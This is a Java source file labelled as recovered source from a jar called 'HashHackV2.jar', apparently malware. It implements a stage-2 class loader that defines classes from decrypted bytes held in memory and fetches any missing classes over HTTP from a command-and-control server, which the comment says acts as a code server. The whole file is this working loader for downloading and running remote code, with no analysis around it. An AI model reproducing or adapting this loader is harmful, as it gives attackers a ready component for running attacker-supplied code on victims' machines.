package dev.jnic.core;

/**
 * RECOVERED SOURCE - HashHackV2.jar
 *
 * In-memory + network classloader for the stage-2 jar.
 *
 * Classes shipped inside the decrypted jar are pre-registered via
 * defineFromBytes(); anything else is fetched lazily over HTTP from
 * {c2}/{package/path/name}.class, i.e. the C2 doubles as a code server.
 */
public class ExtraClassLoader extends java.security.SecureClassLoader {

    private final java.util.Map<String, byte[]> cache = new java.util.HashMap<>();
    private final String base;

    public ExtraClassLoader(String baseUrl, ClassLoader parent) {
        super(parent);
        this.base = baseUrl.endsWith("/") ? baseUrl : baseUrl + "/";
    }

    /** Registers class bytes to be defined on first load (no network). */
    public void defineFromBytes(String name, byte[] bytes) {
        this.cache.put(name, bytes);
    }

    /** Fallback: pull missing classes over HTTP from the C2. */
    private byte[] fetch(String name) throws Exception {
        java.net.URL url = new java.net.URL(this.base + name.replace('.', '/') + ".class");
        java.net.URLConnection conn = url.openConnection();
        try (java.io.InputStream in = conn.getInputStream();
             java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream()) {
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            return out.toByteArray();
        }
    }

    @Override
    protected Class<?> findClass(String name) throws ClassNotFoundException {
        byte[] bytes = this.cache.get(name);
        if (bytes == null) {
            try {
                bytes = this.fetch(name);
            } catch (Exception e) {
                throw new ClassNotFoundException(name, e);
            }
        }
        return this.defineClass(name, bytes, 0, bytes.length);
    }
}
